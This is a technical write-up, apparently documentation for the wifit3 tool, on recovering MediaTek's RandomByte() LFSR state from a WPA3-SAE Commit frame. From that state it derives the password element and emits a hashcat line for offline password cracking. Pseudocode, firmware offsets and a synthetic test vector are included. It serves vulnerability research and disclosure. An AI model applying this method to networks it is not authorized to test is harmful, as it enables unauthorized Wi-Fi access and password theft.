# SAEnguine: from a MediaTek SAE Commit to a hashcat line (Hunting & Pecking)

Input: one SAE Commit frame sent by the access point (AP).
Output: one hashcat `-m 49800` line (`SAE*01*...`).

1. Find the AP's SAE Commit in the capture.
2. Its scalar was made from MediaTek's `RandomByte()` generator.
3. The scalar is `(rand + mask) mod r`; `rand` and `mask` are 64 bytes from that generator.
4. Recover the generator's 32-bit state from the scalar.
5. The state gives `mask`; `mask` and the Commit's element give the password element (PWE).
6. Write PWE.x, both MAC addresses and the SSID as one line.

Firmware facts below were checked in the `mt_wifi.ko` driver of a GL.iNet GL-MT3000 (MediaTek
MT7981, GL.iNet firmware 4.8.1, mt_wifi 7.6.7.1, aarch64). They are cited as `function+offset`.

## 1. The frames

### The AP's SAE Commit (needed)

An SAE Commit is an Authentication frame. Offsets are from the start of the 802.11 header (no
radiotap, no FCS). "LE" = little-endian, "BE" = big-endian.

| Offset | Size | 802.11 name | Wireshark field | scapy field | Value |
|---|---|---|---|---|---|
| 0 | 1 | Frame Control, byte 0 | `wlan.fc.type_subtype == 0x000b` | `Dot11.type`, `Dot11.subtype` | `0xB0`: type 0 (management), subtype 11 (Authentication) |
| 1 | 1 | Frame Control, byte 1 (flags) | `wlan.fc.tods`, `wlan.fc.fromds` | `Dot11.FCfield` | To DS = 0, From DS = 0 |
| 4 | 6 | Address 1 (receiver) | `wlan.ra` | `Dot11.addr1` | the station (client) MAC |
| 10 | 6 | Address 2 (transmitter) | `wlan.ta` | `Dot11.addr2` | the AP MAC |
| 16 | 6 | Address 3 (BSSID) | `wlan.bssid` | `Dot11.addr3` | the AP MAC: equal to Address 2 |
| 24 | 2 LE | Authentication Algorithm Number | `wlan.fixed.auth.alg` | `Dot11Auth.algo` | 3 = SAE |
| 26 | 2 LE | Authentication Transaction Sequence Number | `wlan.fixed.auth_seq` | `Dot11Auth.seqnum` | 1 = Commit |
| 28 | 2 LE | Status Code | `wlan.fixed.status_code` | `Dot11Auth.status` | 0 = Hunting & Pecking. 126 = hash-to-element (H2E): not supported |
| 30 | 2 LE | Finite Cyclic Group | `wlan.fixed.finite_cyclic_group` | raw payload | 19 = NIST P-256, bytes `13 00` |
| 32 | 32 BE | Scalar | `wlan.fixed.scalar` | raw payload | commit-scalar |
| 64 | 32 BE | Element, x | `wlan.fixed.finite_field_element` (first 32 bytes) | raw payload | COMMIT-ELEMENT x |
| 96 | 32 BE | Element, y | `wlan.fixed.finite_field_element` (last 32 bytes) | raw payload | COMMIT-ELEMENT y |

- The frame is at least 128 bytes. Bytes after offset 128 are ignored.
- Wireshark shows status 0 as "Successful". It calls the element "Finite Field Element" even on
  group 19, where it is x then y.
- Other status codes (for example 76, 77, 127) are skipped.
- Drop a frame whose radiotap Flags field has the bad-FCS bit (`0x40`, `radiotap.flags.badfcs`)
  set. A damaged Address 1 still gives a line, with the wrong station MAC, that never cracks.
  `pcap2hashcat.py` does not drop these frames yet.

**AP's Commit or station's Commit?** Both sides send a Commit with sequence number 1:

| Commit sent by | Address 1 | Address 2 | Address 3 |
|---|---|---|---|
| the AP (we use this one) | station | AP | AP |
| the station | AP | station | AP |

Keep a Commit only when **Address 2 == Address 3**. The AP's Commit never carries an
anti-clogging token (`wlan.fixed.anti_clogging_token`); a station's Commit can, and then the token
moves the scalar.

Wireshark display filter for the Commits we use:

```
wlan.fixed.auth.alg == 3 && wlan.fixed.auth_seq == 1 && wlan.ta == wlan.bssid
  && wlan.fixed.status_code == 0 && wlan.fixed.finite_cyclic_group == 19
```

### Beacon or probe response (needed, unless `--any-chipset`)

By default, `pcap2hashcat.py` skips an AP unless its beacon or probe response gives the MediaTek
chipset. With `--any-chipset`, the line can be made from the Commit alone. A beacon (byte 0 `0x80`)
or probe response (byte 0 `0x50`) from the same BSSID adds two things:

| Element | ID | Used for | Wireshark field |
|---|---|---|---|
| SSID | 0 | The line's ESSID field. Without it, the field is empty. | `wlan.ssid` |
| Vendor Specific | 221 (`0xDD`) | The chipset (below). The GL-MT3000 sends both MediaTek OUIs. | `wlan.tag.oui` |

- Elements start at offset 36: 24-byte header, then 12 bytes of fixed fields.
- A hidden SSID (empty, or all `0x00`) is ignored.

**The chipset.** The first Vendor Specific element (4 bytes or longer) whose OUI is in this table
gives the chipset; later ones are ignored. The AP is MediaTek only if that first match is
`00:0C:43` or `00:0C:E7`. If the AP's frames give different chipsets, the last one read counts.

| OUI | Chipset |
|---|---|
| `00:10:18` | Broadcom |
| `00:0C:43`, `00:0C:E7` | MediaTek |
| `00:03:7F`, `8C:FD:F0` | Qualcomm |
| `00:E0:4C` | Realtek |

wifit3: `CHIPSET_BY_VENDOR_IE_OUI` in `src/wifit3/dot11/ie.py`.

Wireshark display filter for beacons and probe responses with a MediaTek vendor element (it also
shows frames where another chipset's OUI comes first):

```
(wlan.fc.type_subtype == 0x0005 || wlan.fc.type_subtype == 0x0008)
  && (wlan.tag.oui == 0x000c43 || wlan.tag.oui == 0x000ce7)
```

## 2. `RandomByte()`: MediaTek's generator

`RandomByte()` is a 32-bit linear-feedback shift register (LFSR). Names are those of Ralink's C
source (Linux v2.6.29, `drivers/staging/rt2860`):

```
LFSR_MASK = 0x80000057
ShiftReg                                     # pAd->Mlme.ShiftReg

RandomByte():
    if ShiftReg == 0:
        ShiftReg = jiffies                   # seeded once, on the first call
    R = 0
    for i in 0..7:
        if ShiftReg & 1:
            ShiftReg = ((ShiftReg ^ LFSR_MASK) >> 1) | 0x80000000
            Result = 1
        else:
            ShiftReg = ShiftReg >> 1
            Result = 0
        R = (R << 1) | Result                # first bit out = bit 7 of R
    return R
```

In the GL-MT3000 firmware (`RandomByte+0x0` to `+0x70`):

- The compiler moved the shift before the XOR: `lsr x1, x1, #1`, then `eor x1, x1, x6` with
  `x6 = 0x4000002B` (`= 0x80000057 >> 1`), then `orr x1, x1, #0x80000000`. Same result.
- `ShiftReg` is 64-bit (`ldr`/`str x1, [..., #0xd30]`), but no step sets a bit above 31. Bits above
  31 can only come from the seed:
  - They never change output bytes 1-4: bit 32 needs 32 steps to reach bit 0.
  - They change bytes 5 onward (compared with a 32-bit register seeded with the low 32 bits).
  - After 4 bytes (32 steps) they have left the register: the state is below 2^32, and the 32-bit
    model is exact from then on.
- Inferred, not traced: the driver draws at least 4 bytes before the first Commit, so the 32-bit
  model is exact at every Commit.
- Seeded from `jiffies` when the state is 0 (`+0x10` `cbnz`, `+0x14` load). A nonzero state never
  returns to 0.
- Every output bit is an XOR of some of the 32 state bits (linear over GF(2)). Section 4 depends
  on this.

In wifit3, `src/wifit3/crack/prng.py`: `_RALINK_TAP` is `LFSR_MASK`, `sreg` is `ShiftReg`,
`_ralink_step_forward` is one loop pass, `_ralink_read_byte_forward` is `RandomByte()`,
`ralink_forward_stream(state, n)` is n calls.

## 3. From the byte stream to the scalar

```
r = 0xFFFFFFFF00000000FFFFFFFFFFFFFFFFBCE6FAADA7179E84F3B9CAC2FC632551   # order of P-256

rand = next 32 bytes of RandomByte(), as a big-endian integer
mask = next 32 bytes of RandomByte(), as a big-endian integer
commit-scalar = (rand + mask) mod r
COMMIT-ELEMENT = -(mask * PWE)               # the point with y replaced by p - y
```

In the GL-MT3000 firmware:

| Step | Where |
|---|---|
| The generator is `RandomByte()` (not the copies in `bn_lib` or `crypt_biginteger`) | `sae_handle_auth+0x1b4` → `sae_prepare_commit+0x7c` → `sae_derive_commit+0x5c/+0x70` → `sae_gen_rand+0x88` `bl RandomByte` |
| `rand` first, then `mask`, 32 bytes each, big-endian | `BN_bin2bn+0x74..+0x90` |
| Each value is drawn again if it is 0, 1 or ≥ r, up to 100 times | `sae_gen_rand+0x120/+0x130/+0x144` |
| commit-scalar = `BN_mod_add(rand, mask, r)` | `sae_derive_commit` |
| Both values are drawn again if the scalar is 0 or 1 | `sae_derive_commit` |
| COMMIT-ELEMENT: y replaced by p − y | `ecc_point_inverse+0x58` |

- Both values are below r, so `(rand + mask) mod r` is `rand + mask`, minus r once if it is ≥ r.
- Recovery needs `rand` and `mask` to be 64 bytes in a row. Only a redraw of `mask` breaks that. A
  redraw of `rand`, or of both after a scalar of 0 or 1, still leaves the final `rand` and `mask` in
  a row. Only state `0x7fffffcd` gives a 32-byte value ≥ r, so a `mask` redraw happens about 1 time
  in 2^32.
- Not settled: `RandomByte()` takes no lock. If another part of the driver calls it between the
  `rand` and `mask` draws, the bytes are not in a row and that Commit can't be recovered.

wifit3: `rand_and_mask` and `scalar_of` in `src/wifit3/crack/state_search.py`.

## 4. Recovering the state from the scalar

Trying every state means 2^32 (about 4.3 billion) candidates; the SAEnguine paper's C search does
that in about 10 s. wifit3 solves for the state instead: `recover_state` in
`src/wifit3/crack/state_search.py`, about 0.2 s in Python.

**The equations.** Every bit of `rand` and `mask` is an XOR of state bits. Build the 32-bit
coefficient masks once:

```
for k in 0..255:                             # bit 0 is the least significant bit
    A[k] = bit j set if bit k of rand is 1 for state (1 << j)     # RAND_BIT_COEFFICIENTS
    B[k] = bit j set if bit k of mask is 1 for state (1 << j)     # MASK_BIT_COEFFICIENTS

# then, for any state s:
#   bit k of rand = parity(A[k] & s)         # parity = XOR of all bits
#   bit k of mask = parity(B[k] & s)
```

Bit order: stream bit 0 is the first bit out of `RandomByte()`. Bit k of `rand` is stream bit
255 − k; bit k of `mask` is stream bit 511 − k. So the search below starts at bit 0, the last bit
out of each value. A port that indexes the byte stream directly must reverse the order.

**The totals.** `rand` and `mask` are both below r (section 3), so `rand + mask` is the scalar (no
subtraction) or the scalar + r:

```
recover_state(scalar):
    totals = [scalar + r]
    if scalar < r:
        totals.append(scalar)
    for T in totals:
        states = search_carries(T, 0, 0, {})
        if states:
            return states[0]
    return None
```

For nearly every Commit, T = `scalar + r` has 257 bits: it is ≥ 2^256 for every scalar
≥ 2^256 − r (about 2^224).

**The search.** Add from the lowest bit up. At bit k, with carry c into that bit,
`T_k = rand_k XOR mask_k XOR c`. The carry out is `c` if `rand_k != mask_k`, else `rand_k`. Each
bit gives one equation; an unknown carry is guessed:

```
search_carries(T, k, carry, equations):
    if equations has 32 rows:                         # state fixed
        s = solve(equations)
        rand, mask = 64 bytes of RandomByte() from s
        return [s] if rand + mask == T else []        # compares all 257 bits
    if k == 256:                                      # guards the A[k] index; never reached (below)
        return []
    t = bit k of T
    e = add_equation(equations, A[k] ^ B[k], t ^ carry)   # rand_k XOR mask_k = t XOR carry
    if e is None:
        return []                                     # contradiction
    if t ^ carry == 1:                                # rand_k != mask_k: carry passes through
        return search_carries(T, k + 1, carry, e)
    found = []                                        # rand_k == mask_k: carry out = rand_k
    for guess in (0, 1):
        g = add_equation(e, A[k], guess)              # rand_k = guess
        if g is not None:
            found += search_carries(T, k + 1, guess, g)
    return found
```

**The linear algebra.** `equations` maps a pivot (the highest set bit of a row) to
`(coefficients, value)`, meaning `parity(coefficients & s) == value`: Gaussian elimination over
GF(2), one row at a time.

```
add_equation(equations, coefficients, value):
    while coefficients != 0:
        p = highest set bit of coefficients
        if p not in equations:
            return a copy of equations, plus {p: (coefficients, value)}   # each branch keeps its own
        coefficients ^= equations[p].coefficients
        value        ^= equations[p].value
    return equations if value == 0 else None          # 0 = 0: nothing new. 0 = 1: contradiction

solve(equations):                                     # 32 rows, pivots 0..31
    s = 0
    for p in 0..31, lowest first:
        coefficients, value = equations[p]
        known_bits = coefficients & s & ~(1 << p)     # all below p, so already solved
        s |= (value ^ parity(known_bits)) << p
    return s
```

- The final check compares all 257 bits of `rand + mask` with T. A port with 256-bit integers must
  compare the carry out of bit 255 too.
- Every branch has 32 equations by bit 31, or ends in a contradiction: the rows `A[k] ^ B[k]` for
  k = 0..31 alone have rank 32 (computed). So the search reads only bits 0 to 31 of T before the
  final check, and `k == 256` is never reached.

**Why it is fast.** Each bit adds one equation; about half also add a guess that splits the
search. After about 32 equations the state is fixed. The result is a few thousand candidate states,
not 2^32:

| Scalars (Python, one CPU core) | Candidate states (`solve()` calls) | Time per search |
|---|---|---|
| 300 from random states: all recovered | median 2,348, min 272, max 5,179 | median 0.16 s, max 0.36 s |
| 100 random, not from `RandomByte()`: none recovered | median 3,041, min 1,122, max 5,407 | median 0.20 s, max 0.36 s |

## 5. From the state to the PWE

```
(x, y) = COMMIT-ELEMENT
if x >= p or y >= p or y^2 != x^3 - 3x + b mod p:   # p = P-256 field prime, b = P-256 constant
    give up                                          # not a point on P-256: a damaged frame
state = recover_state(commit-scalar)                 # section 4
if no state:
    give up
mask = bytes 33-64 of RandomByte() from the state
PWE = (mask^-1 mod r) * (-COMMIT-ELEMENT)           # -(x, y) = (x, p - y)
```

The AP sends `COMMIT-ELEMENT = -(mask * PWE)`. Negate it and multiply by the inverse of `mask`.

- The curve check comes first. A frame with a good scalar and a damaged element would give a
  wrong PWE and a line that never cracks. `pcap2hashcat.py` then tries the AP's oldest Commit.
- No second scalar check: `recover_state` already checked `rand + mask == T` on all 257 bits.

wifit3: `recover_pwe` in `scripts/sae/pcap2hashcat.py`; `pwe_from_commit` and `curve_y_squared`
in `src/wifit3/crack/sae.py`.

**Why only PWE.x goes in the line.** In Hunting & Pecking, a password guess gives PWE.x directly:

```
for counter in 1, 2, ...:
    pwd-seed  = HMAC-SHA256(key = max(MAC_AP, MAC_STA) || min(MAC_AP, MAC_STA),
                            password || counter)
    pwd-value = HMAC-SHA256(pwd-seed, 01 00 || "SAE Hunting and Pecking" || p || 00 01)
    if pwd-value < p and pwd-value is the x of a curve point:
        PWE.x = pwd-value
        stop
```

- `counter` is 1 octet. `p` is 32 bytes, big-endian. The MACs are 6-byte strings; max and min
  compare them byte by byte (`memcmp`).
- A cracker compares `pwd-value` with PWE.x. No square root, no Legendre symbol.
- hashcat mode 49800 runs counters 1 to 40. 40 is hostap's minimum
  (`dragonfly_min_pwe_loop_iter(19)`). It is enough to crack: each counter gives a valid x about
  half the time, so the first valid counter is above 40 about 1 time in 2^40.
- The SSID is not an input to Hunting & Pecking, so the ESSID field is not needed to crack.
- Hash-to-element PWEs depend on the SSID and are not covered by type `01`.

## 6. The `SAE*01*` line

```
SAE*01*<PWE.x>*<AP MAC>*<station MAC>*<ESSID>
```

| # | Field | Format | From |
|---|---|---|---|
| 1 | Signature | `SAE` | fixed |
| 2 | Type | `01` = Hunting & Pecking on group 19. hashcat rejects other types. | fixed |
| 3 | PWE.x | 64 hex digits, big-endian, zero-padded | section 5 |
| 4 | AP MAC | 12 hex digits, no separators | Commit Address 2 |
| 5 | Station MAC | 12 hex digits, no separators | Commit Address 1 |
| 6 | ESSID | 0 to 64 hex digits (0 to 32 bytes); **may be empty** | SSID element |

- wifit3 writes lowercase hex.
- An empty ESSID is fine: hashcat only uses it as a hint word for `-a 9`.
- hashcat sorts the two MACs itself (larger first) to build the HMAC key.

## Test vector (synthetic)

State `0x12345678`, password `password`, AP `02:00:00:00:00:01`, station `02:00:00:00:00:02`,
SSID `example`. hashcat `-m 49800` cracks both lines below with `password`.

AP's Commit frame, 128 bytes:

```
b0 00 00 00 02 00 00 00 00 02 02 00 00 00 00 01
02 00 00 00 00 01 00 00 03 00 01 00 00 00 13 00
b6 4e 5e c7 0a f5 5e 4e 3b ff f4 d4 c2 03 b6 00
76 94 0a 8e bd bb 8f 68 d8 48 b5 1b 04 d9 62 18
34 30 55 f0 13 99 79 51 7a 33 f0 6d 6d d6 6f 6c
8d 74 ad 85 3f 34 e3 dc 2e a6 15 de b5 8f 70 61
9d 01 28 64 df 95 fd ec ba f2 da 75 5c 56 67 22
83 c7 d4 d6 b0 15 1a e4 c5 f4 4f 17 b3 f1 a5 2b
```

| Value | Hex |
|---|---|
| state | `12345678` |
| first 8 `RandomByte()` bytes | `12d0569430fd13d3` |
| rand | `12d0569430fd13d35752ab38c5454bce1ea40bdbf44c85835dfcf5bb9a638d83` |
| mask | `a37e0832d9f84a7ae4ad499bfcbe6a3257effeb2c96f09e57a4bbf5f6a75d495` |
| scalar (`rand + mask < r`) | `b64e5ec70af55e4e3bfff4d4c203b60076940a8ebdbb8f68d848b51b04d96218` |
| element x | `343055f0139979517a33f06d6dd66f6c8d74ad853f34e3dc2ea615deb58f7061` |
| element y | `9d012864df95fdecbaf2da755c56672283c7d4d6b0151ae4c5f44f17b3f1a52b` |
| PWE.x | `b3782afd596fb9424bdf46cb8af7093ae45d6839b27d0ea4c8114bc1b00bb91f` |
| PWE.y | `ab1b247e6c4c7bdd50bc2e8a34d143850036d1ea8bc04cf37944a33a4e72ed87` |

```
SAE*01*b3782afd596fb9424bdf46cb8af7093ae45d6839b27d0ea4c8114bc1b00bb91f*020000000001*020000000002*6578616d706c65
SAE*01*b3782afd596fb9424bdf46cb8af7093ae45d6839b27d0ea4c8114bc1b00bb91f*020000000001*020000000002*
```

## Sources

- SAEnguine paper: https://subjective.work/blog/saenguine/en.html
- Ralink `RandomByte()` and `LFSR_MASK`: Linux v2.6.29, `drivers/staging/rt2860/common/mlme.c` and
  `drivers/staging/rt2860/mlme.h`, https://github.com/torvalds/linux/tree/v2.6.29/drivers/staging/rt2860
- hostap SAE: `src/common/sae.c` and `src/common/dragonfly.c`, https://w1.fi/cgit/hostap/tree/src/common
- hashcat mode 49800: `src/modules/module_49800.c`, https://github.com/hashcat/hashcat
- wifit3: the files named above, https://github.com/derv82/wifit3
- GL-MT3000 firmware: `mt_wifi.ko` from GL.iNet firmware 4.8.1 (mt_wifi 7.6.7.1).
